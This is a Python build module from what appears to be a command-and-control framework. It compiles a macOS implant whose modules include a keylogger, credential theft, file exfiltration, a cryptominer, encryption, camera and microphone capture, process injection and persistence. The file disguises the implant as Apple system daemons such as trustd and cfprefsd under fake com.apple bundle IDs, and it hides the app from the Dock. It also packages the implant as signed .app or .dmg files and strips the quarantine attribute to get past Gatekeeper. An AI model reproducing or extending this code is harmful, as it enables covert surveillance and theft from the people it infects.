"""
macOS implant build pipeline.

Flow:
  generate_macos_source(config) → build_dir  (renders templates/macos/*.j2)
  compile_macos(build_dir, config) → Path | None
    → compile x64 and/or arm64 with osxcross clang
    → lipo merge into universal fat binary (when arch == 'universal')
    → [optional] create .app bundle
    → [optional] create .dmg via dmgbuild
    → [optional] ad-hoc codesign
    → return output path
"""

import json
import os
import secrets
import shutil
import stat
import subprocess
import zipfile
from datetime import datetime
from pathlib import Path

from .constants import (
    TEMPLATE_DIR, get_output_dir, jinja_env, jinja_env_mod,
    get_osxcross_compiler, has_osxcross,
    OSXCROSS_DIR,
)
from .str_crypt import make_str_crypt_context

MACOS_TEMPLATE_DIR = TEMPLATE_DIR / "macos"

# Process masquerade presets — convincing Apple service names with matching
# bundle IDs, LaunchAgent labels, and real argv[0] paths.
_MACOS_PROCESS_PRESETS: dict[str, dict] = {
    "cfprefsd": {
        "app_name":    "cfprefsd",
        "bundle_id":   "com.apple.cfprefsd",
        "binary_name": "cfprefsd",
        "argv0_path":  "/usr/libexec/cfprefsd",
        "la_label":    "com.apple.cfprefsd.xpc.daemon",
    },
    "nsurlsessiond": {
        "app_name":    "nsurlsessiond",
        "bundle_id":   "com.apple.nsurlsessiond",
        "binary_name": "nsurlsessiond",
        "argv0_path":  "/usr/libexec/nsurlsessiond",
        "la_label":    "com.apple.nsurlsessiond",
    },
    "trustd": {
        "app_name":    "trustd",
        "bundle_id":   "com.apple.trustd",
        "binary_name": "trustd",
        "argv0_path":  "/usr/libexec/trustd",
        "la_label":    "com.apple.trustd.agent",
    },
    "configd": {
        "app_name":    "configd",
        "bundle_id":   "com.apple.configd",
        "binary_name": "configd",
        "argv0_path":  "/usr/libexec/configd",
        "la_label":    "com.apple.configd",
    },
    "useractivityd": {
        "app_name":    "useractivityd",
        "bundle_id":   "com.apple.useractivityd",
        "binary_name": "useractivityd",
        "argv0_path":  "/usr/libexec/useractivityd",
        "la_label":    "com.apple.useractivityd",
    },
    "syncservicesd": {
        "app_name":    "syncservicesd",
        "bundle_id":   "com.apple.syncservicesd",
        "binary_name": "syncservicesd",
        "argv0_path":  "/usr/libexec/syncservicesd",
        "la_label":    "com.apple.syncservicesd",
    },
    "parsecd": {
        "app_name":    "parsecd",
        "bundle_id":   "com.apple.parsecd",
        "binary_name": "parsecd",
        "argv0_path":  "/usr/libexec/parsecd",
        "la_label":    "com.apple.parsecd",
    },
}

# macOS frameworks linked for every build
_MACOS_FRAMEWORKS_BASE = [
    "CoreFoundation",
    "Security",
    "IOKit",
    "SystemConfiguration",
]
# Screenshot module uses dlopen() at runtime for CoreGraphics/ImageIO — never statically linked.
# Keeping this list empty avoids EFILogin/OctagonTrust initializer crashes on macOS 15 Sequoia.
_MACOS_FRAMEWORKS_SCREENSHOT: list[str] = []

# Modules supported on macOS (others are silently skipped at template render)
_MACOS_SUPPORTED_MODULES = frozenset({
    "shell",
    "recon",
    "screenshot",
    "keylogger",
    "credentials",
    "clipboard",
    "file_exfil",
    "persistence",
    "miner",
    "encrypt",
    "selfdestruct",
    "process_inject",
    "evasion",
    "watchdog",
    "camera",
    "microphone",
})


def _macos_tmpl(name: str):
    """Load a template from templates/macos/, fall back to None.

    Module templates read optional per-module option keys, so they use the
    lenient env; core macOS templates use the strict one.
    """
    env = jinja_env_mod if name.startswith("modules/") else jinja_env
    try:
        return env.get_template(f"macos/{name}")
    except Exception:
        return None


def _render_or_skip(name: str, ctx: dict, dest: Path) -> bool:
    tmpl = _macos_tmpl(name)
    if tmpl is None:
        return False
    dest.write_text(tmpl.render(**ctx))
    return True


def generate_macos_source(config: dict) -> Path:
    """Render macOS Jinja2 templates into a build directory and return it."""
    build_id = f"{config['name']}_{secrets.token_hex(4)}"
    build_dir = get_output_dir() / build_id
    build_dir.mkdir(parents=True, exist_ok=True)

    target_arch = config.get("target", {}).get("arch", "x64")
    macos_cfg   = config.get("macos", {}) or {}

    transports = config.get("transports", [])
    if not transports:
        t = config.get("transport", "tcp")
        transports = [t] if t else ["tcp"]
    config["transports"] = transports

    if "http" in transports:
        config.setdefault("malleable_poll_uri", "/api/config/{sid}")
        config.setdefault("malleable_exfil_uri", "/api/report")
        config.setdefault("malleable_poll_headers", [])
        config.setdefault("malleable_exfil_headers", [])
        config.setdefault("malleable_exfil_transform", "none")
        config.setdefault("malleable_exfil_json_key", "")
        config.setdefault("malleable_server_transform", "none")
        config.setdefault("malleable_server_json_key", "")

    kill_date_str = config.get("kill_date", "")
    if kill_date_str:
        try:
            dt = datetime.fromisoformat(kill_date_str.replace("Z", "+00:00"))
            config["kill_date"] = int(dt.timestamp())
        except (ValueError, TypeError):
            config["kill_date"] = 0
    else:
        config["kill_date"] = 0

    transport_key = secrets.token_bytes(32)
    config["transport_key_hex"] = transport_key.hex()
    config["transport_key"] = "{ " + ", ".join(f"0x{b:02x}" for b in transport_key) + " }"
    config["transport_key_len"] = len(transport_key)

    _sc_strings = {
        "c2_host": config.get("c2_host", ""),
        "poll_uri": config.get("malleable_poll_uri", config.get("c2_uri", "")),
        "exfil_uri": config.get("malleable_exfil_uri", config.get("c2_uri", "")),
    }
    sc = make_str_crypt_context({k: v for k, v in _sc_strings.items() if v})

    # ── Process preset resolution ─────────────────────────────────────────
    preset_name = macos_cfg.get("process_preset", "")
    preset      = _MACOS_PROCESS_PRESETS.get(preset_name, {})

    # Preset values win over manual config; manual config wins over defaults.
    _app_name    = preset.get("app_name",    macos_cfg.get("app_name",    "Sync Services"))
    _bundle_raw  = preset.get("bundle_id",   f"com.apple.{macos_cfg.get('bundle_id', 'syncservicesd')}")
    _bundle_id   = _bundle_raw if _bundle_raw.startswith("com.") else f"com.apple.{_bundle_raw}"
    _argv0_path  = preset.get("argv0_path",  macos_cfg.get("argv0_path",
                              f"/usr/libexec/{_app_name.replace(' ', '').lower()}"))
    _la_label    = preset.get("la_label",    _bundle_id)

    # Write resolved preset back so _bundle_app / _create_dmg / downstream
    # build steps all see the same names without re-resolving.
    macos_cfg["_resolved_app_name"]   = _app_name
    macos_cfg["_resolved_bundle_id"]  = _bundle_id
    macos_cfg["_resolved_argv0_path"] = _argv0_path
    macos_cfg["_resolved_la_label"]   = _la_label

    ctx = {
        "config":          config,
        "macos":           macos_cfg,
        "build_timestamp": datetime.utcnow().isoformat(),
        "target_os":       "macos",
        "target_arch":     target_arch,
        "sc":              sc,
        "bundle_id":       _bundle_id,
        "app_name":        _app_name,
        "argv0_path":      _argv0_path,
        "la_label":        _la_label,
        "bundle_version":  macos_cfg.get("bundle_version", "1.0"),
        "persistence":     macos_cfg.get("persistence", "launchagent_user"),
        "keylogger_prompt": macos_cfg.get("keylogger_prompt", False),
        "hidden":          config.get("execution", {}).get("hidden", True),
    }

    # ── Shared support headers from main template dir ─────────────────────────
    # str_crypt.h — XChaCha20-based build-time string encryption
    try:
        tmpl = jinja_env.get_template("str_crypt.h.j2")
        (build_dir / "str_crypt.h").write_text(tmpl.render(**ctx))
    except Exception:
        pass

    # hotpatch.h / hotpatch.c — g_hp mutable config struct + hp_init / hp_apply
    for _hp in ["hotpatch.h", "hotpatch.c"]:
        try:
            tmpl = jinja_env.get_template(f"{_hp}.j2")
            (build_dir / _hp).write_text(tmpl.render(**ctx))
        except Exception:
            pass

    # covirt_stub.h is a no-op stub needed by c2_cmd.c
    shutil.copy2(TEMPLATE_DIR / "covirt_stub.h", build_dir / "covirt_stub.h")

    # ── Core source files ──────────────────────────────────────────────────────
    for name in ["c2_main.c", "c2_cmd.c", "c2_cmd.h",
                 "c2_crypto.c", "c2_crypto.h",
                 "c2_exfil.c", "c2_exfil.h", "c2_encode.c", "c2_encode.h"]:
        _render_or_skip(f"{name}.j2", ctx, build_dir / name)

    # c2_aes.h — header needed by mod_shell; macOS c2_crypto.c already provides
    # the implementations, so only render the header (not the .c) to avoid duplicates.
    try:
        tmpl = jinja_env.get_template("c2_aes.h.j2")
        (build_dir / "c2_aes.h").write_text(tmpl.render(**ctx))
    except Exception:
        pass

    # ── Transport files ────────────────────────────────────────────────────────
    transport_map = {
        "tcp":  "c2_transport_tcp",
        "http": "c2_transport_http",
        "dns":  "c2_transport_dns",
    }
    for tr in transports:
        base = transport_map.get(tr)
        if base:
            for ext in ["c", "h"]:
                _render_or_skip(f"{base}.{ext}.j2", ctx, build_dir / f"{base}.{ext}")

    # ── Process / file inspection ───────────────────────────────────────────────
    # The shared mod_sysinfo template carries a Linux and a macOS branch, so the
    # macOS implant gets proclist, proc and fs through the same code path.
    for ext in ["c", "h"]:
        _render_or_skip(f"modules/mod_sysinfo.{ext}.j2", ctx,
                        build_dir / f"mod_sysinfo.{ext}")

    # ── Module files ────────────────────────────────────────────────────────────
    for mod in config.get("capabilities", []):
        mod_name = mod["name"]
        if mod_name not in _MACOS_SUPPORTED_MODULES:
            continue
        ctx_mod = {**ctx, "mod": mod}
        for ext in ["c", "m", "h"]:
            _render_or_skip(f"modules/mod_{mod_name}.{ext}.j2", ctx_mod,
                            build_dir / f"mod_{mod_name}.{ext}")

    # ── Info.plist (for .app and .dmg formats) ─────────────────────────────────
    output_format = config.get("execution", {}).get("output_format", "macho")
    if output_format in ("app", "dmg"):
        _render_or_skip("Info.plist.j2", ctx, build_dir / "Info.plist")
        _render_or_skip("launchagent.plist.j2", ctx, build_dir / "launchagent.plist")

    config.pop("saas_privkey_pem", None)
    config.pop("server_sign_privkey_pem", None)
    (build_dir / "build_config.json").write_text(json.dumps(config, indent=2))
    return build_dir


def _compile_single(build_dir: Path, config: dict, arch: str, out_name: str) -> Path | None:
    """Compile all .c files for a single arch. Returns output path or None."""
    compiler_info = get_osxcross_compiler(arch)
    if not compiler_info:
        (build_dir / "compile_error.log").write_text(
            f"osxcross compiler not found for arch: {arch}")
        return None

    cc       = compiler_info["cc"]
    ld       = compiler_info.get("ld", "")
    bin_dir  = compiler_info["bin_dir"]

    # Ensure osxcross bin_dir is on PATH so the compiler can find its own tools.
    # LD_LIBRARY_PATH must include osxcross/lib so libxar.so.1 (needed by the
    # osxcross Mach-O linker) is found at link time.
    env = os.environ.copy()
    env["PATH"] = bin_dir + os.pathsep + env.get("PATH", "")
    osxcross_lib = str(Path(bin_dir).parent / "lib")
    existing_ldpath = env.get("LD_LIBRARY_PATH", "")
    env["LD_LIBRARY_PATH"] = osxcross_lib + (os.pathsep + existing_ldpath if existing_ldpath else "")
    darwin_triple = f"{'x86_64' if arch == 'x64' else 'aarch64'}-apple-darwin25.1"
    env["OSXCROSS_HOST"] = darwin_triple
    env["MACOSX_DEPLOYMENT_TARGET"] = "11.0"

    sources = list(build_dir.glob("*.c")) + list(build_dir.glob("*.m"))
    if not sources:
        (build_dir / "compile_error.log").write_text("No C sources found")
        return None

    out_path = build_dir / out_name

    # Frameworks — base set only; screenshot module uses dlopen() and needs no static link
    cap_names = {c.get("name", "") if isinstance(c, dict) else str(c)
                 for c in config.get("capabilities", [])}
    active_frameworks = list(_MACOS_FRAMEWORKS_BASE)
    # Keylogger uses CGEventTap APIs from ApplicationServices/CoreGraphics
    if "keylogger" in cap_names:
        active_frameworks.append("ApplicationServices")
    # Camera/microphone use AVFoundation, CoreImage, CoreMedia, Foundation
    if "camera" in cap_names or "microphone" in cap_names:
        active_frameworks.append("Foundation")
        active_frameworks.append("AVFoundation")
        active_frameworks.append("CoreImage")
    if "camera" in cap_names:
        active_frameworks.append("CoreMedia")
    framework_flags: list[str] = []
    for fw in active_frameworks:
        framework_flags += ["-framework", fw]

    # Transport-based defines
    transports = config.get("transports", [])
    if not transports:
        t = config.get("transport", "tcp")
        transports = [t] if t else ["tcp"]
    transport_defines = []
    if "http" in transports:
        transport_defines.append("-DHTTP_TRANSPORT")
        http_port = config.get("http_port", 8443)
        transport_defines.append(f"-DHT_PORT_OVERRIDE={http_port}")
    if "tcp" in transports:
        transport_defines.append("-DTCP_TRANSPORT")
    if "dns" in transports:
        transport_defines.append("-DDNS_TRANSPORT")

    arch_flag = "-arch x86_64" if arch == "x64" else "-arch arm64"

    # Add -lsqlite3 when credentials module is present (uses sqlite3.h)
    sqlite_flag = ["-lsqlite3"] if any("mod_credentials" in s.name for s in sources) else []
    # -lobjc needed for clipboard, camera, and microphone (use ObjC runtime)
    objc_flag = ["-lobjc"] if cap_names & {"clipboard", "camera", "microphone"} else []

    fuse_ld = [f"-fuse-ld={ld}"] if ld and Path(ld).exists() else []

    cmd = [
        cc,
        *arch_flag.split(),
        "-mmacosx-version-min=11.0",
        "-Os", "-s",
        *fuse_ld,
        "-I", str(build_dir),
        *objc_flag,
        *transport_defines,
        *[str(s) for s in sources],
        *framework_flags,
        *sqlite_flag,
        "-o", str(out_path),
    ]

    result = subprocess.run(cmd, capture_output=True, text=True, timeout=300, env=env)
    if result.returncode != 0:
        (build_dir / "compile_error.log").write_text(
            f"Command: {' '.join(cmd)}\n\nSTDOUT:\n{result.stdout}\n\nSTDERR:\n{result.stderr}"
        )
        return None

    return out_path


def _lipo_merge(x64_bin: Path, arm64_bin: Path, out_path: Path, bin_dir: str) -> bool:
    """Merge two single-arch Mach-O binaries into a universal fat binary."""
    lipo_name = "x86_64-apple-darwin25.1-lipo"
    lipo = shutil.which(lipo_name) or str(Path(bin_dir) / lipo_name)
    env = os.environ.copy()
    env["PATH"] = bin_dir + os.pathsep + env.get("PATH", "")
    result = subprocess.run(
        [lipo, "-create", str(x64_bin), str(arm64_bin), "-output", str(out_path)],
        capture_output=True, text=True, timeout=60, env=env,
    )
    return result.returncode == 0


def _strip_binary(binary: Path, arch: str, bin_dir: str) -> None:
    strip_name = f"{'x86_64' if arch == 'x64' else 'aarch64'}-apple-darwin25.1-strip"
    strip = shutil.which(strip_name) or str(Path(bin_dir) / strip_name)
    env = os.environ.copy()
    env["PATH"] = bin_dir + os.pathsep + env.get("PATH", "")
    subprocess.run([strip, "-x", str(binary)], capture_output=True, timeout=30, env=env)


_SYSTEM_ICON_CANDIDATES = [
    # Generic app icon from CoreTypes bundle (macOS host only)
    "/System/Library/CoreServices/CoreTypes.bundle/Contents/Resources/GenericApplicationIcon.icns",
    "/System/Library/CoreServices/Finder.app/Contents/Resources/Finder.icns",
    # Fallback: any .icns in a common location
    "/System/Library/Extensions/IONetworkingFamily.kext/Contents/Resources/Network.icns",
]


def _find_icon(macos_cfg: dict) -> Path | None:
    """Return a Path to an .icns file, or None if nothing is available."""
    operator_path = macos_cfg.get("icon_path", "")
    if operator_path and Path(operator_path).exists():
        return Path(operator_path)
    for candidate in _SYSTEM_ICON_CANDIDATES:
        if Path(candidate).exists():
            return Path(candidate)
    return None


def _bundle_app(binary: Path, build_dir: Path, config: dict) -> Path:
    """
    Create a .app bundle from the compiled binary.
    Returns path to the .app directory.
    Preserves Unix permissions (0o755 on the binary) in the zip-like dir layout.
    """
    macos_cfg  = config.get("macos", {}) or {}
    app_name   = macos_cfg.get("_resolved_app_name",  macos_cfg.get("app_name",  "Sync Services"))
    bundle_id  = macos_cfg.get("_resolved_bundle_id", f"com.apple.{macos_cfg.get('bundle_id', 'syncservicesd')}")
    exe_name   = app_name.replace(" ", "")

    app_dir     = build_dir / f"{exe_name}.app"
    contents    = app_dir / "Contents"
    macos_dir   = contents / "MacOS"
    res_dir     = contents / "Resources"

    for d in [macos_dir, res_dir]:
        d.mkdir(parents=True, exist_ok=True)

    # PkgInfo — required by the bundle format; Finder uses it to identify app type
    (contents / "PkgInfo").write_bytes(b"APPL????")

    # Copy binary with executable bit
    dest_bin = macos_dir / exe_name
    shutil.copy2(str(binary), str(dest_bin))
    dest_bin.chmod(dest_bin.stat().st_mode | stat.S_IXUSR | stat.S_IXGRP | stat.S_IXOTH)

    # Info.plist from rendered template or fallback
    plist_src = build_dir / "Info.plist"
    if plist_src.exists():
        shutil.copy2(str(plist_src), str(contents / "Info.plist"))
    else:
        hidden = config.get("execution", {}).get("hidden", True)
        (contents / "Info.plist").write_text(_info_plist_fallback(
            exe_name, bundle_id,
            version=macos_cfg.get("bundle_version", "1.0"),
            lsui_element=hidden,
        ))

    # AppIcon.icns — optional; macOS uses generic icon if absent, but presence
    # makes the bundle look more authentic in Finder / Launchpad.
    icon_src = _find_icon(macos_cfg)
    if icon_src:
        shutil.copy2(str(icon_src), str(res_dir / "AppIcon.icns"))

    return app_dir


def _info_plist_fallback(exe_name: str, bundle_id: str,
                          version: str = "1.0", lsui_element: bool = True) -> str:
    lsui = "<true/>" if lsui_element else "<false/>"
    return f"""<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN"
  "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>CFBundleExecutable</key>
    <string>{exe_name}</string>
    <key>CFBundleIdentifier</key>
    <string>{bundle_id}</string>
    <key>CFBundleName</key>
    <string>{exe_name}</string>
    <key>CFBundleVersion</key>
    <string>{version}</string>
    <key>CFBundleShortVersionString</key>
    <string>{version}</string>
    <key>CFBundlePackageType</key>
    <string>APPL</string>
    <key>CFBundleInfoDictionaryVersion</key>
    <string>6.0</string>
    <key>LSMinimumSystemVersion</key>
    <string>11.0</string>
    <key>LSUIElement</key>
    {lsui}
    <key>CFBundleIconFile</key>
    <string>AppIcon</string>
    <key>NSHighResolutionCapable</key>
    <true/>
    <key>NSSupportsAutomaticGraphicsSwitching</key>
    <true/>
</dict>
</plist>
"""


def _create_dmg(app_path: Path, build_dir: Path, config: dict) -> Path | None:
    """
    Create a .dmg containing the .app bundle using dmgbuild.
    Returns path to the .dmg or None if dmgbuild is unavailable.
    """
    try:
        import dmgbuild  # type: ignore
    except ImportError:
        (build_dir / "dmg_error.log").write_text(
            "dmgbuild not installed — run: pip install dmgbuild\n"
        )
        return None

    macos_cfg  = config.get("macos", {}) or {}
    app_name   = macos_cfg.get("_resolved_app_name", macos_cfg.get("app_name", "Sync Services"))
    exe_name   = app_name.replace(" ", "")
    dmg_path   = build_dir / f"{exe_name}.dmg"

    settings = {
        "files":        [str(app_path)],
        "symlinks":     {"Applications": "/Applications"},
        "icon_locations": {
            f"{exe_name}.app": (100, 100),
            "Applications":    (300, 100),
        },
        "background":   "builtin-arrow",
        "window_rect":  ((100, 100), (420, 220)),
        "icon_size":    80,
        "text_size":    12,
    }

    try:
        dmgbuild.build_dmg(
            filename=str(dmg_path),
            volume_name=app_name,
            settings=settings,
        )
        return dmg_path if dmg_path.exists() else None
    except Exception as exc:
        (build_dir / "dmg_error.log").write_text(str(exc))
        return None


_ENTITLEMENTS_PLIST = """\
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN"
  "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>com.apple.security.app-sandbox</key>
    <false/>
    <key>com.apple.security.get-task-allow</key>
    <false/>
    <key>com.apple.security.network.client</key>
    <true/>
    <key>com.apple.security.files.user-selected.read-write</key>
    <true/>
</dict>
</plist>
"""


def _write_entitlements(build_dir: Path) -> Path:
    """Write a minimal entitlements plist and return its path."""
    p = build_dir / "entitlements.plist"
    p.write_text(_ENTITLEMENTS_PLIST)
    return p


def _dev_sign(path: Path, p12_path: str, p12_password: str,
              team_id: str, entitlements: Path | None = None) -> bool:
    """
    Sign with a Developer ID Application .p12 cert via rcodesign.
    Returns True on success. Requires rcodesign >= 0.22 in PATH.

    The hardened-runtime flag (`--code-signature-flags runtime`) is required
    for notarization — include it even if notarization is a manual step.
    """
    rcodesign = shutil.which("rcodesign")
    if not rcodesign or not Path(p12_path).exists():
        return False

    cmd = [
        rcodesign, "sign",
        "--p12-file", p12_path,
        "--p12-password", p12_password,
        "--code-signature-flags", "runtime",
    ]
    if team_id:
        cmd += ["--team-name", team_id]
    if entitlements and entitlements.exists():
        cmd += ["--entitlements-xml-path", str(entitlements)]
    cmd.append(str(path))

    result = subprocess.run(cmd, capture_output=True, text=True, timeout=120)
    return result.returncode == 0


def _remove_quarantine(path: Path) -> None:
    """Strip com.apple.quarantine xattr. No-op on Linux (xattr unavailable)."""
    xattr = shutil.which("xattr")
    if not xattr:
        return
    subprocess.run(
        [xattr, "-rd", "com.apple.quarantine", str(path)],
        capture_output=True, timeout=15,
    )


def _adhoc_sign(path: Path, bin_dir: str, entitlements: Path | None = None) -> bool:
    """
    Ad-hoc sign a Mach-O binary or .app bundle using rcodesign or the
    osxcross-bundled codesign_allocate wrapper (if available).
    Falls back to no-op silently — ad-hoc signing is optional for cross-builds.
    """
    # Try rcodesign (Rust-based, fully cross-platform Apple codesign)
    rcodesign = shutil.which("rcodesign")
    if rcodesign:
        cmd = [rcodesign, "sign"]
        if entitlements and entitlements.exists():
            cmd += ["--entitlements-xml-path", str(entitlements)]
        cmd.append(str(path))
        result = subprocess.run(cmd, capture_output=True, text=True, timeout=60)
        return result.returncode == 0

    # Try osxcross-bundled ldid (ad-hoc only, no entitlements)
    ldid = shutil.which("ldid") or str(Path(bin_dir) / "ldid")
    if Path(ldid).exists():
        env = os.environ.copy()
        env["PATH"] = bin_dir + os.pathsep + env.get("PATH", "")
        # ldid -S<entitlements.plist> (no space before path is correct ldid syntax)
        if entitlements and entitlements.exists():
            sign_arg = f"-S{entitlements}"
        else:
            sign_arg = "-S"
        result = subprocess.run(
            [ldid, sign_arg, str(path)],
            capture_output=True, text=True, timeout=60, env=env,
        )
        return result.returncode == 0

    return False  # skip silently


def compile_macos(build_dir: Path, config: dict) -> Path | None:
    """
    Full macOS compile → lipo → bundle → dmg → sign pipeline.
    Returns the final output path on success, None on failure.
    """
    target_arch   = config.get("target", {}).get("arch", "x64")
    output_format = config.get("execution", {}).get("output_format", "macho")
    name          = config.get("name", "implant")

    # ── Determine which arches to compile ──────────────────────────────────────
    arches = []
    if target_arch == "universal":
        arches = ["x64", "arm64"]
    else:
        arches = [target_arch]

    # Validate at least one compiler is available
    for arch in arches:
        if not has_osxcross(arch):
            (build_dir / "compile_error.log").write_text(
                f"osxcross compiler for {arch} not found. "
                f"Install osxcross to /opt/osxcross (or set OSXCROSS_DIR)."
            )
            return None

    compiler_info = get_osxcross_compiler(arches[0])
    bin_dir = compiler_info["bin_dir"] if compiler_info else str(OSXCROSS_DIR / "bin")

    # ── Compile each arch ──────────────────────────────────────────────────────
    arch_bins: dict[str, Path] = {}
    for arch in arches:
        out_name = f"{name}_{arch}"
        bin_path = _compile_single(build_dir, config, arch, out_name)
        if bin_path is None:
            return None
        _strip_binary(bin_path, arch, bin_dir)
        arch_bins[arch] = bin_path

    # ── lipo merge if universal ────────────────────────────────────────────────
    if target_arch == "universal":
        fat_path = build_dir / name
        ok = _lipo_merge(arch_bins["x64"], arch_bins["arm64"], fat_path, bin_dir)
        if not ok:
            (build_dir / "compile_error.log").write_text(
                "lipo merge failed — check compile_error.log for individual arch errors"
            )
            return None
        # Clean up single-arch intermediates
        for p in arch_bins.values():
            p.unlink(missing_ok=True)
        binary = fat_path
    else:
        binary = arch_bins[arches[0]]
        # Rename to clean name
        final = build_dir / name
        binary.rename(final)
        binary = final

    binary.chmod(binary.stat().st_mode | stat.S_IXUSR | stat.S_IXGRP | stat.S_IXOTH)

    entitlements = _write_entitlements(build_dir)

    # ── Signing config — prefer Developer ID over ad-hoc ──────────────────────
    _sc_cfg = config.get("_sign_cfg", {})
    _p12_path     = _sc_cfg.get("macos_sign_p12_path", "")
    _p12_password = _sc_cfg.get("macos_sign_p12_password", "")
    _team_id      = _sc_cfg.get("macos_team_id", "")
    _dev_enabled  = bool(_sc_cfg.get("macos_sign_enabled", False) and _p12_path)

    def _sign(path: Path) -> None:
        if _dev_enabled:
            ok = _dev_sign(path, _p12_path, _p12_password, _team_id, entitlements)
            if ok:
                return
        _adhoc_sign(path, bin_dir, entitlements)

    # ── .app bundle ────────────────────────────────────────────────────────────
    if output_format in ("app", "dmg"):
        app_path = _bundle_app(binary, build_dir, config)
        _sign(app_path)
        _remove_quarantine(app_path)

        if output_format == "dmg":
            dmg_path = _create_dmg(app_path, build_dir, config)
            if dmg_path and dmg_path.exists():
                _remove_quarantine(dmg_path)
                return dmg_path
            # Fall through to returning the .app if dmgbuild failed
            # (log already written by _create_dmg)

        # Return a zip of the .app so it can be downloaded as a single file,
        # preserving the internal executable bit via ZipInfo.external_attr
        zip_path = build_dir / f"{app_path.name}.zip"
        _zip_app_bundle(app_path, zip_path)
        return zip_path

    # ── Plain Mach-O ───────────────────────────────────────────────────────────
    _sign(binary)
    _remove_quarantine(binary)
    return binary


def _zip_app_bundle(app_path: Path, zip_path: Path) -> None:
    """
    Zip a .app bundle preserving Unix permissions on the inner executable.
    Python's zipfile needs external_attr set explicitly for the exec bit.
    """
    with zipfile.ZipFile(str(zip_path), "w", zipfile.ZIP_DEFLATED) as zf:
        for file_path in sorted(app_path.rglob("*")):
            arc_name = str(file_path.relative_to(app_path.parent))
            info = zipfile.ZipInfo(arc_name)
            info.compress_type = zipfile.ZIP_DEFLATED
            if file_path.is_symlink():
                # Store symlink target
                info.create_system = 3  # Unix
                info.external_attr = (stat.S_IFLNK | 0o755) << 16
                zf.writestr(info, os.readlink(str(file_path)))
            elif file_path.is_file():
                file_stat = file_path.stat()
                unix_mode = file_stat.st_mode
                info.external_attr = unix_mode << 16
                with open(str(file_path), "rb") as f:
                    zf.writestr(info, f.read())
